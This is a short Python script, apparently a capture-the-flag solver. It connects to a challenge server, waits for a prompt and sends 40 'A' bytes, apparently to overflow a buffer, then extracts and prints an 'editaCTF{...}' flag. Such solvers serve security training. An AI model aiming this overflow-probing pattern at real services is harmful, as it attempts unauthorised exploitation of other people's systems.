#!/usr/bin/env python3
"""usage: solve.py HOST PORT"""
import socket, sys

with socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=15) as s:
    data = b""
    while b"there?\n" not in data:
        data += s.recv(4096) or sys.exit("closed early")
    s.sendall(b"A" * 40)
    while b"}" not in data:
        data += s.recv(4096) or sys.exit(f"closed early: {data!r}")
    print(data[data.index(b"editaCTF{"):data.index(b"}") + 1].decode())
